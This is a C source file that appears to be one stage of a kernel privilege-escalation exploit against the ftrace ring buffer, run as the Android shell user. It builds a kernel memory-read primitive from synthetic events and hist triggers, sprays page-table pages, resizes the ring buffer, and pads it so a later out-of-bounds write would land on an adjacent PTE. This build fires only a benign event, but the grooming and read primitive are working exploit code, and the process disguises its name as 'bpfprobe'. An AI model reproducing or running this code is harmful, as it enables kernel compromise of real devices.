// SPDX-License-Identifier: MPL-2.0
// Copyright (C) 2026 UNNUM-769c88155844 research contributors
/* stage4a_769c.c - UNNUM-769c88155844 (769c) Stage 4a: safe cross-page geometry test.
 *
 * Runs as shell (uid 2000). Performs shrink + all-CPU PTE spray + grow,
 * verifies via the 99163 read primitive (on a separate read CPU) that the
 * grown ring page N1's physical neighbour page is one of our PTE pages
 * (first qword == PTE_zero), then fills P/Q/N1 with trace_marker padding so
 * the next synthetic event lands at ring offset 4056 of the target page, and
 * triggers a BENIGN synthetic event (cc_t long x, 20 bytes, in-page, no OOB
 * copy) to validate the geometry.  In "oob" mode (not used here) it would
 * trigger cc769 long[] st with the real PTE payload.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define HIST        TR "/events/kmem/rss_stat/hist"
#define UHID        "/dev/uhid"
#define PTE_ZERO    0x01600000ca142fc3ULL

static int g_fail = 0;
static int g_tcpu = 6;      /* target ring CPU */
static int g_rcpu = 5;      /* CPU for 99163 read events */
static int g_pid = 0;
static int g_marker_fd = -1;
static int g_stats_fd = -1;
static int g_uhid_fd = -1;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static char g_mbuf[4096];
static int g_orig_buf_kb = 16387;

/* state for cleanup */
static int g_ccs_synth = 0, g_ccs_enable = 0, g_ccs_hist_added = 0;
static char g_ccs_hist[320];
static int g_syn_created = 0, g_syn_enable = 0;
static int g_meas_hist_added = 0, g_expl_hist_added = 0;
static char g_meas_hist[256], g_expl_hist[512];
static char g_syn_name[32] = "cc_t";
static char g_syn_def[64] = "cc_t long x";
static char g_action[64] = ".cc_t($v)";

static void logmsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    fputs("S4A769C: ", stdout);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) { logmsg("open_append %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_append %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) { logmsg("open_plain %s: %s", path, strerror(errno)); return -1; }
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { logmsg("write_plain %s rc=%zd e=%d", path, n, e); return -1; }
    return 0;
}
static int reset_trace(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    close(fd);
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int read_stats(long *entries, long *bytes) {
    char buf[1024];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1;
    buf[n] = 0;
    *entries = -1; *bytes = -1;
    char *p = strstr(buf, "entries:");
    if (p) *entries = strtol(p + 8, NULL, 10);
    p = strstr(buf, "bytes:");
    if (p) *bytes = strtol(p + 6, NULL, 10);
    return (*entries >= 0 && *bytes >= 0) ? 0 : -1;
}
static int pool_init(void) {
    g_pool_sz = 16 << 20;
    g_pool = mmap(NULL, g_pool_sz, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (g_pool == MAP_FAILED) { g_pool = NULL; return -1; }
    g_pool_off = 0;
    return 0;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static int pin_cpu(int cpu) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        logmsg("sched_setaffinity(%d) failed: %s", cpu, strerror(errno));
        return -1;
    }
    return 0;
}
static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth; buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}
static int pad_write(int cnt) {
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) {
        logmsg("marker write cnt=%d rc=%zd errno=%d (%s)", cnt, n, errno, strerror(errno));
        return -1;
    }
    return 0;
}
static uint64_t parse_hist_size_max(void) {
    static char buf[16384];
    if (read_file(HIST, buf, sizeof(buf)) < 0) return 0;
    uint64_t best = 0;
    char *p = buf;
    while ((p = strstr(p, "{ size:")) != NULL) {
        p += 7;
        while (*p == ' ') p++;
        char *end = NULL;
        unsigned long long v = strtoull(p, &end, 16);
        if (end != p && v > best) best = (uint64_t)v;
        if (end == p) p++; else p = end;
    }
    return best;
}

/* ---------------- 99163 read primitive (cc_s) ---------------- */
static int parse_cc_s(const uint8_t *raw, size_t len, uint8_t *out, int outsz) {
    size_t off = 16;
    while (off + 4 <= len) {
        uint32_t hdr;
        memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) {
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4; doff = 8;
            if (evlen < 8 || evlen > len - off) break;
        } else if (tl <= 28) {
            evlen = (size_t)tl * 4 + 4; doff = 4;
            if (evlen > len - off) break;
        } else if (tl == 29) {
            if (td == 0) break;
            if (off + 8 > len) break;
            uint32_t dl; memcpy(&dl, raw + off + 4, 4);
            evlen = (size_t)dl + 4;
            if (evlen < 8 || evlen > len - off) break;
            off += evlen; continue;
        } else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        const uint8_t *p = raw + off + doff;
        size_t plen = evlen - doff;
        if (plen >= 17) {
            uint16_t d_off, d_len;
            memcpy(&d_off, p + 8, 2);
            memcpy(&d_len, p + 10, 2);
            if (d_off == 16 && d_len >= 1 && d_len <= 4096 &&
                plen >= (size_t)16 + d_len &&
                p[16 + d_len - 1] == 0 &&
                plen == (((size_t)16 + d_len + 3) & ~(size_t)3)) {
                int n = (int)d_len - 1;
                if (n > outsz - 1) n = outsz - 1;
                memcpy(out, p + 16, (size_t)n);
                out[n] = 0;
                return n;
            }
        }
        off += evlen;
    }
    return -1;
}
static void ccs_hist_remove(void) {
    if (g_ccs_hist_added) {
        char s[400];
        snprintf(s, sizeof(s), "!%s", g_ccs_hist);
        write_append(TRIG, s);
        g_ccs_hist_added = 0;
    }
}
static int synth_read(uint64_t addr, uint8_t *out, int outsz) {
    char rawp[128];
    snprintf(rawp, sizeof(rawp), TR "/per_cpu/cpu%d/trace_pipe_raw", g_rcpu);
    ccs_hist_remove();
    if (g_expl_hist_added) { /* cannot coexist with the read hist */
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_expl_hist);
        write_append(TRIG, s);
        g_expl_hist_added = 0;
    }
    snprintf(g_ccs_hist, sizeof(g_ccs_hist),
             "hist:keys=common_pid:ptr=0x%llx:onmatch(kmem.rss_stat).cc_s($ptr)",
             (unsigned long long)addr);
    if (write_append(TRIG, g_ccs_hist) != 0) return -1;
    g_ccs_hist_added = 1;
    if (reset_trace() != 0) return -1;
    write_plain(TR "/events/kmem/rss_stat/enable", "1");
    if (write_plain(TRACING_ON, "1") != 0) return -1;
    if (fault_page() != 0) {
        write_plain(TRACING_ON, "0");
        write_plain(TR "/events/kmem/rss_stat/enable", "0");
        return -1;
    }
    write_plain(TRACING_ON, "0");
    write_plain(TR "/events/kmem/rss_stat/enable", "0");
    int rfd = open(rawp, O_RDONLY | O_NONBLOCK);
    if (rfd < 0) { logmsg("synth_read: open raw failed: %s", strerror(errno)); return -1; }
    uint8_t raw[4096];
    ssize_t n = read(rfd, raw, sizeof(raw));
    close(rfd);
    if (n < 16) { logmsg("synth_read(0x%llx): raw n=%zd", (unsigned long long)addr, n); return -1; }
    int pr = parse_cc_s(raw, (size_t)n, out, outsz);
    if (pr < 0) logmsg("synth_read(0x%llx): parse failed n=%zd", (unsigned long long)addr, n);
    return pr;
}
static int read_u64(uint64_t addr, uint64_t *out) {
    uint8_t b[8] = {0};
    int pos = 0, calls = 0;
    while (pos < 8 && calls < 10) {
        uint8_t s[300];
        int n = synth_read(addr + (uint64_t)pos, s, sizeof(s));
        calls++;
        if (n < 0) return -1;
        int rem = 8 - pos;
        int take = n < rem ? n : rem;
        if (take > 0) memcpy(b + pos, s, (size_t)take);
        pos += take;
        if (pos < 8) { b[pos] = 0; pos++; }
    }
    if (pos < 8) return -1;
    memcpy(out, b, 8);
    return 0;
}

/* ---------------- PTE spray ---------------- */
static uint8_t *spray_pte_pages(int regions, const char *tag) {
    size_t len = (size_t)regions * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) { logmsg("spray mmap failed: %s", strerror(errno)); return NULL; }
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < regions; i++) {
        volatile uint8_t *p = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*p;
    }
    logmsg("spray[%s] done: regions=%d base=0x%llx", tag, regions, (unsigned long long)base);
    return (uint8_t *)base;
}

/* ---------------- cleanup ---------------- */
static void ccs_teardown(void) {
    ccs_hist_remove();
    if (g_ccs_enable) {
        write_append(TRIG, "!enable_event:synthetic:cc_s");
        g_ccs_enable = 0;
        write_append(TRIG, "disable_event:synthetic:cc_s");
        fault_page();
        write_append(TRIG, "!disable_event:synthetic:cc_s");
    }
    if (g_ccs_synth) {
        write_append(SYNTH, "!cc_s");
        g_ccs_synth = 0;
    }
}
static void cleanup(void) {
    logmsg("cleanup: start");
    write_plain(TRACING_ON, "0");
    if (g_expl_hist_added) {
        char s[600];
        snprintf(s, sizeof(s), "!%s", g_expl_hist);
        write_append(TRIG, s);
        g_expl_hist_added = 0;
    }
    if (g_meas_hist_added) {
        char s[300];
        snprintf(s, sizeof(s), "!%s", g_meas_hist);
        write_append(TRIG, s);
        g_meas_hist_added = 0;
    }
    ccs_teardown();
    if (g_syn_enable) {
        char ee[128];
        snprintf(ee, sizeof(ee), "!enable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        g_syn_enable = 0;
        snprintf(ee, sizeof(ee), "disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
        fault_page();
        snprintf(ee, sizeof(ee), "!disable_event:synthetic:%s", g_syn_name);
        write_append(TRIG, ee);
    }
    if (g_syn_created) {
        char ee[64];
        snprintf(ee, sizeof(ee), "!%s", g_syn_name);
        write_append(SYNTH, ee);
        g_syn_created = 0;
    }
    {
        char b[32];
        snprintf(b, sizeof(b), "%d", g_orig_buf_kb);
        write_plain(TR "/buffer_size_kb", b);
    }
    reset_trace();
    if (g_uhid_fd >= 0) { close(g_uhid_fd); g_uhid_fd = -1; }
    logmsg("cleanup: done");
}

static int precheck(void) {
    char buf[4096];
    int ok = 1;
    if (read_file(TRACING_ON, buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK tracing_on != 0"); ok = 0; }
    if (read_file(SYNTH, buf, sizeof(buf)) < 0 || buf[0] != '\0') { logmsg("PRECHECK synth not empty: [%s]", buf); ok = 0; }
    if (read_file(TRIG, buf, sizeof(buf)) < 0 || strstr(buf, "hist:") || strstr(buf, "enable_event:") || strstr(buf, "disable_event:")) {
        logmsg("PRECHECK trigger active: [%s]", buf); ok = 0;
    }
    if (read_file(TR "/events/kmem/rss_stat/enable", buf, sizeof(buf)) < 0 || atoi(buf) != 0) { logmsg("PRECHECK rss_stat enable != 0"); ok = 0; }
    if (read_file(TR "/options/overwrite", buf, sizeof(buf)) < 0 || atoi(buf) != 1) { logmsg("PRECHECK overwrite != 1"); ok = 0; }
    if (read_file(TR "/buffer_size_kb", buf, sizeof(buf)) < 0) { logmsg("PRECHECK no buffer_size_kb"); ok = 0; }
    else g_orig_buf_kb = atoi(buf);
    if (g_orig_buf_kb != 16387) { logmsg("PRECHECK buffer_size_kb=%d != 16387", g_orig_buf_kb); ok = 0; }
    if (!ok) return -1;
    logmsg("PRECHECK ok buffer=%d", g_orig_buf_kb);
    return 0;
}

int main(int argc, char **argv) {
    int spray_n = 4096;
    uint64_t slide = 0x24bf000000ULL;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "oob") == 0) { logmsg("oob mode not enabled in this build"); return 2; }
        if (strcmp(argv[i], "safe") == 0) continue;
    }
    if (argc > 1 && argv[1][0] != 's' && argv[1][0] != 'o') slide = strtoull(argv[1], NULL, 0);
    if (argc > 2) spray_n = atoi(argv[2]);
    if (argc > 3) g_rcpu = atoi(argv[3]);
    g_pid = (int)syscall(SYS_gettid);
    prctl(PR_SET_NAME, "bpfprobe", 0, 0, 0);
    logmsg("start tid=%d uid=%d slide=0x%llx spray=%d target_cpu=%d read_cpu=%d",
           g_pid, (int)getuid(), (unsigned long long)slide, spray_n, g_tcpu, g_rcpu);
    if (precheck() != 0) { logmsg("ABORT precheck"); return 2; }
    if (pin_cpu(g_tcpu) != 0) { logmsg("ABORT pin"); return 2; }
    if (pool_init() != 0) { logmsg("ABORT pool"); return 2; }
    memset(g_mbuf, 'A', sizeof(g_mbuf));
    touch_stack(16);
    g_marker_fd = open(TR "/trace_marker", O_WRONLY);
    if (g_marker_fd < 0) { logmsg("ABORT marker: %s", strerror(errno)); return 2; }
    {
        char p[128];
        snprintf(p, sizeof(p), TR "/per_cpu/cpu%d/stats", g_tcpu);
        g_stats_fd = open(p, O_RDONLY);
        if (g_stats_fd < 0) { logmsg("ABORT stats: %s", strerror(errno)); return 2; }
    }

    /* Phase 1: read primitive (cc_s) */
    if (write_append(SYNTH, "cc_s char[] s") != 0) { logmsg("ABORT cc_s"); cleanup(); return 3; }
    g_ccs_synth = 1;
    if (write_append(TRIG, "enable_event:synthetic:cc_s") != 0) { logmsg("ABORT ccs enable"); cleanup(); return 3; }
    g_ccs_enable = 1;
    fault_page(); /* warm-up clears SOFT_DISABLED */
    logmsg("cc_s ready");

    /* Phase 2: shrink to 2 pages, all-CPU PTE spray, grow to 3 pages */
    if (write_plain(TR "/buffer_size_kb", "7") != 0) { logmsg("ABORT shrink"); cleanup(); return 5; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("shrink: buffer_size_kb=%s (expect 7)", cur);
        check(atoi(cur) == 7, "shrink_to_2_pages");
    }
    for (int c = 0; c < 8; c++) {
        pin_cpu(c);
        if (spray_pte_pages(spray_n, "A") == NULL) { logmsg("ABORT spray cpu%d", c); cleanup(); return 5; }
    }
    pin_cpu(g_tcpu);
    if (write_plain(TR "/buffer_size_kb", "11") != 0) { logmsg("ABORT grow"); cleanup(); return 5; }
    {
        char cur[64]; read_file(TR "/buffer_size_kb", cur, sizeof(cur));
        logmsg("grow: buffer_size_kb=%s (expect 11)", cur);
        check(atoi(cur) == 11, "grow_to_3_pages");
    }

    /* Phase 3: verify structure on read CPU (resets all rings at each read) */
    pin_cpu(g_rcpu);
    uint64_t global_trace_rt = 0xffffffc0827a4f38ULL + slide;
    uint64_t p = 0, tr_buf = 0, buffers = 0, cpu_buf = 0;
    if (read_u64(global_trace_rt + 0x20, &p) != 0 || (p >> 48) != 0xffff) { logmsg("ABORT trace_buffer"); cleanup(); return 4; }
    tr_buf = p;
    if (read_u64(tr_buf + 0x48, &p) != 0) { logmsg("ABORT buffers"); cleanup(); return 4; }
    buffers = p;
    if (read_u64(buffers + (uint64_t)g_tcpu * 8, &p) != 0 || (p >> 48) != 0xffff) { logmsg("ABORT cpu_buffer"); cleanup(); return 4; }
    cpu_buf = p;
    uint64_t nr_pages = 0;
    read_u64(cpu_buf + 0x28, &nr_pages);
    logmsg("cpu_buffer.nr_pages=%llu (expect 3)", (unsigned long long)nr_pages);
    check(nr_pages == 3, "nr_pages_3");

    uint64_t bp[3] = {0, 0, 0}, pg[3] = {0, 0, 0};
    read_u64(cpu_buf + 0x38, &bp[0]);
    read_u64(bp[0] + 0x00, &bp[1]); bp[1] &= ~3ULL;
    read_u64(bp[1] + 0x00, &bp[2]); bp[2] &= ~3ULL;
    logmsg("bpages P=0x%llx Q=0x%llx N1=0x%llx", (unsigned long long)bp[0], (unsigned long long)bp[1], (unsigned long long)bp[2]);
    int good[3] = {0, 0, 0};
    for (int i = 0; i < 3; i++) {
        if (!bp[i] || (bp[i] >> 48) != 0xffff) continue;
        read_u64(bp[i] + 0x38, &pg[i]);
        int in_dm = (pg[i] >= 0xffffff8000000000ULL && pg[i] < 0xffffffc000000000ULL);
        logmsg("bp[%d] page=0x%llx pfn=0x%llx in_dm=%d", i, (unsigned long long)pg[i],
               (unsigned long long)((pg[i] - 0xffffff8000000000ULL) >> 12), in_dm);
        if (!in_dm) continue;
        uint64_t nb = pg[i] + 4096;
        uint64_t q0 = 0, q1 = 0, q2 = 0, q3 = 0;
        int r0 = read_u64(nb, &q0);
        int r1 = read_u64(nb + 8, &q1);
        int r2 = read_u64(nb + 16, &q2);
        int r3 = read_u64(nb + 24, &q3);
        good[i] = (r0 == 0 && r1 == 0 && r2 == 0 && r3 == 0 &&
                   q0 == PTE_ZERO && q1 == 0 && q2 == 0 && q3 == 0);
        logmsg("bp[%d] neighbour pfn=0x%llx q0=0x%llx q1=0x%llx q2=0x%llx q3=0x%llx good=%d",
               i, (unsigned long long)((nb - 0xffffff8000000000ULL) >> 12),
               (unsigned long long)q0, (unsigned long long)q1, (unsigned long long)q2,
               (unsigned long long)q3, good[i]);
    }
    int target = -1;
    if (good[2]) target = 2;
    else if (good[0]) target = 0;
    else if (good[1]) target = 1;
    logmsg("VERIFY P=%d Q=%d N1=%d -> target_idx=%d", good[0], good[1], good[2], target);
    check(target >= 0, "target_neighbour_is_our_pte_page");
    if (target < 0) { cleanup(); logmsg("RESULT fail_count=%d", g_fail); return 1; }

    /* Phase 4: remove read hist, set up benign synth event, measure, pad, trigger */
    ccs_hist_remove();
    pin_cpu(g_tcpu);
    if (write_append(SYNTH, g_syn_def) != 0) { logmsg("ABORT synth create"); cleanup(); return 6; }
    g_syn_created = 1;
    {
        char ee[128];
        snprintf(ee, sizeof(ee), "enable_event:synthetic:%s", g_syn_name);
        if (write_append(TRIG, ee) != 0) { logmsg("ABORT synth enable"); cleanup(); return 6; }
    }
    g_syn_enable = 1;
    fault_page(); /* warm-up */
    /* measure rss_stat size */
    snprintf(g_meas_hist, sizeof(g_meas_hist),
             "hist:keys=size.hex if common_pid == %d && member == 1", g_pid);
    if (write_append(TRIG, g_meas_hist) != 0) { logmsg("ABORT meas hist"); cleanup(); return 6; }
    g_meas_hist_added = 1;
    fault_page();
    uint64_t S_m = parse_hist_size_max();
    logmsg("S_m=0x%llx", (unsigned long long)S_m);
    {
        char s[300];
        snprintf(s, sizeof(s), "!%s", g_meas_hist);
        write_append(TRIG, s);
        g_meas_hist_added = 0;
    }
    if (S_m == 0) { logmsg("ABORT measure"); cleanup(); return 6; }
    uint64_t S_next = S_m + 0x1000;
    snprintf(g_expl_hist, sizeof(g_expl_hist),
             "hist:keys=common_pid:v=size+0x0:onmatch(kmem.rss_stat)%s if common_pid == %d && member == 1 && size == 0x%llx",
             g_action, g_pid, (unsigned long long)S_next);
    if (write_append(TRIG, g_expl_hist) != 0) { logmsg("ABORT expl hist"); cleanup(); return 6; }
    g_expl_hist_added = 1;
    {
        static char tb[4096];
        read_file(TRIG, tb, sizeof(tb));
        check(strstr(tb, g_action) != NULL, "expl_hist_registered");
        if (!strstr(tb, g_action)) { logmsg("trigger now: [%s]", tb); cleanup(); return 6; }
    }

    /* padding: fill pages 0..target-1 (4080 each), target 4056 */
    logmsg("phase5: padding target_idx=%d (write order P,Q,N1)", target);
    long exp_entries = 0, exp_bytes = 0;
    if (write_plain(TRACING_ON, "1") != 0) { logmsg("ABORT tracing_on"); cleanup(); return 7; }
    int padfail = 0;
    for (int i = 0; i <= target && !padfail; i++) {
        for (int k = 0; k < 34 && !padfail; k++)
            if (pad_write(94) != 0) padfail = 1;
        if (!padfail) {
            if (i < target) { if (pad_write(110) != 0) padfail = 1; } /* 136 -> 4080 */
            else { if (pad_write(88) != 0) padfail = 1; }            /* 112 -> 4056 */
        }
        if (i < target) { exp_entries += 35; exp_bytes += 4080; }
        else { exp_entries += 35; exp_bytes += 4056; }
    }
    if (padfail) { write_plain(TRACING_ON, "0"); logmsg("ABORT padding"); cleanup(); return 7; }
    long e = -1, b = -1;
    read_stats(&e, &b);
    logmsg("pre-trigger stats entries=%ld bytes=%ld (expect %ld/%ld)", e, b, exp_entries, exp_bytes);
    if (!(e == exp_entries && b == exp_bytes)) {
        write_plain(TRACING_ON, "0");
        logmsg("pre-trigger stats mismatch -> abort without trigger");
        check(0, "pre_trigger_stats");
        cleanup();
        return 7;
    }
    check(1, "pre_trigger_stats");
    if (fault_page() != 0) { write_plain(TRACING_ON, "0"); logmsg("ABORT trigger fault"); cleanup(); return 7; }
    write_plain(TRACING_ON, "0");
    long e2 = -1, b2 = -1;
    read_stats(&e2, &b2);
    logmsg("post-trigger stats entries=%ld bytes=%ld (expect %ld/%ld)", e2, b2, exp_entries + 1, exp_bytes + 20);
    check(e2 == exp_entries + 1 && b2 == exp_bytes + 20, "post_trigger_stats_plus20");
    if (!(e2 == exp_entries + 1 && b2 == exp_bytes + 20)) { cleanup(); return 7; }

    /* verify the event landed at target page ring offset 4056:
     * ring header at page+16+4056, trace_entry at +4060, field x at +4068 */
    logmsg("phase6: verify event location in target page");
    pin_cpu(g_rcpu);
    {
        uint64_t hdr = 0, ent = 0, fld = 0;
        int rh = read_u64(pg[target] + 16 + 4056, &hdr);
        int re = read_u64(pg[target] + 16 + 4060, &ent);
        int rf = read_u64(pg[target] + 16 + 4068, &fld);
        logmsg("target page+4056 hdr=0x%llx (r=%d) entry=0x%llx (r=%d) field=0x%llx (r=%d) expect field=0x%llx",
               (unsigned long long)hdr, rh, (unsigned long long)ent, re,
               (unsigned long long)fld, rf, (unsigned long long)S_next);
        check(rh == 0 && (hdr & 0x1f) == 4, "event_header_at_4056_len20");
        check(re == 0 && (uint32_t)(ent & 0xffff) != 0 && (uint32_t)(ent >> 32) == (uint32_t)g_pid,
              "event_entry_type_pid_at_4060");
        check(rf == 0 && fld == S_next, "event_field_value_at_4068");
    }

    cleanup();
    logmsg("RESULT fail_count=%d", g_fail);
    return g_fail ? 1 : 0;
}
